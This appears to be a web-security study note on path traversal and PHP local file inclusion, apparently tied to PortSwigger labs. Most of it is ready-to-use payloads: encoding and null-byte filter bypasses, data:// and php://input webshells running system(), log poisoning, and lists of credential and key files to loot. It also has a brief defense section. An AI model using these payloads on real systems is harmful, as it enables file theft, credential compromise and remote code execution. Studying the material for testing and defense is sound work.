# 📂 Path Traversal (Directory Traversal / LFI)
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** A parameter names a file the server reads/includes, and you can inject `../` to climb out of the intended directory.
>
> **FLOW:** FIND FILE PARAM → INJECT `../` → BYPASS FILTERS → READ FILES → (PHP) ESCALATE LFI→RCE
>
> **PRIMARY CHECKS:** `../../../../etc/passwd` · `....//` · URL-encoded `%2e%2e%2f` · null byte
>
> **GOAL:** Read arbitrary files (configs, creds, source); with PHP include, escalate to RCE.

---

## 🎯 OBJECTIVE

Anything that takes a filename (`?file=`, `?page=`, `?lang=`, image loaders) may let you walk the filesystem with `../`. Read-only traversal leaks `/etc/passwd`, source code, and config secrets. When the sink is a PHP `include()`/`require()` (Local File Inclusion), you can go further — wrappers and log poisoning turn file-read into **code execution**.

---

# 🔎 01 — DETECTION

> [!CHECK]
> Replace the filename with a traversal to a known file and confirm its contents return.
```text
../../../../../../etc/passwd
..\..\..\..\windows\win.ini          # Windows
```

---

# 💥 02 — EXPLOITATION

## Filter bypasses
```text
....//....//....//etc/passwd          # strips "../" once → "../" remains
..%2f..%2f..%2fetc/passwd             # URL-encoded
..%252f..%252f                        # double URL-encoded
%2e%2e%2f%2e%2e%2f                    # fully encoded
/var/www/images/../../../etc/passwd   # if a base path is prepended
../../../etc/passwd%00.png            # null byte truncates required ext (old PHP)
....\/....\/                          # mixed slashes
```

## PHP wrappers (LFI)
```text
php://filter/convert.base64-encode/resource=index.php   # read source as base64
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+   # data:// RCE
php://input    (POST body = <?php system($_GET['c']);?>)        # if allow_url_include
expect://id
```

## LFI → RCE escalation
> [!WHEN]
> You can include a file whose contents you can influence.
```text
# Log poisoning: inject PHP via User-Agent, then include the log
User-Agent: <?php system($_GET['c']); ?>
?file=../../../../var/log/apache2/access.log&c=id

# Also: /proc/self/environ, PHP session files, mail logs
```

---

# 🧭 03 — HIGH-VALUE TARGET FILES

| OS / App | File |
|---|---|
| Linux users | `/etc/passwd` |
| Linux secrets | `/etc/shadow`, `~/.ssh/id_rsa`, `~/.bash_history` |
| Web config | `/var/www/html/config.php`, `.env`, `wp-config.php` |
| Windows | `C:\Windows\win.ini`, `C:\inetpub\...\web.config` |
| Process | `/proc/self/environ`, `/proc/self/cmdline` |

---

# 🧪 04 — VERIFICATION

> [!SUCCESS]
> `/etc/passwd` contents (lines ending `:/bin/bash`) appear, or `php://filter` returns base64 that decodes to source. For LFI→RCE, the included poisoned log runs your `?c=id`.

---

# 🛡️ 05 — DEFENSE

| Control | Why |
|---|---|
| Avoid user input in file paths | Map an ID → fixed filename server-side |
| Canonicalize + verify prefix | `realpath()` then assert it stays in the allowed base dir |
| Allowlist filenames/extensions | Reject `../`, encoded variants, null bytes |
| Disable dangerous PHP wrappers | `allow_url_include=Off` |

---

# ⚡ 06 — QUICK REFERENCE

| Goal | Payload |
|---|---|
| Basic | `../../../../etc/passwd` |
| Strip-once bypass | `....//....//etc/passwd` |
| Encoded | `..%2f..%2f` · `..%252f..%252f` |
| Null byte | `../../etc/passwd%00.png` |
| Read source | `php://filter/convert.base64-encode/resource=index.php` |
| RCE | `data://`, `php://input`, or log poisoning |

---

# 🧠 07 — MUST REMEMBER

> [!ABSTRACT]
> **Traversal and LFI are the same bug at different severities.** If the sink only *reads*, you get file disclosure (still great — `/etc/passwd`, configs, SSH keys). If the sink *includes* (PHP), chain wrappers or log poisoning to RCE. When `../` is stripped, try `....//`, encoding, double-encoding, and null bytes — filters are usually naive single-pass replacements.

---

# 🧰 OPERATOR ARSENAL

### Traversal + bypass bank
```text
../../../../etc/passwd
....//....//....//etc/passwd
..%2f..%2f..%2fetc%2fpasswd          ..%252f..%252f        (double)
%2e%2e%2f%2e%2e%2f
..%c0%af..%c0%af                     (overlong UTF-8)
/legit/path/../../../../etc/passwd   (base-dir prepended)
../../etc/passwd%00.png              (null byte)
```
### LFI → RCE
```text
php://filter/convert.base64-encode/resource=config.php       # read source
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWzBdKTs/Pg==  # data:// exec
# log poisoning: UA=<?php system($_GET[0]);?> then include access.log
expect://id       php://input (POST body = php)
```
### High-value loot
```text
/etc/passwd /etc/shadow ~/.ssh/id_rsa ~/.bash_history
/var/www/html/{config.php,.env,wp-config.php}
/proc/self/environ  /proc/self/cmdline
C:\Windows\win.ini  C:\inetpub\wwwroot\web.config
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Confirmed read with `/etc/passwd`
> - [ ] If `../` stripped → tried `....//`, encoding, double-encoding, null byte
> - [ ] Determined sink: read-only (disclosure) vs include (→RCE)
> - [ ] For PHP include → wrappers / log poisoning for RCE
> - [ ] Grabbed configs/keys for lateral use

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
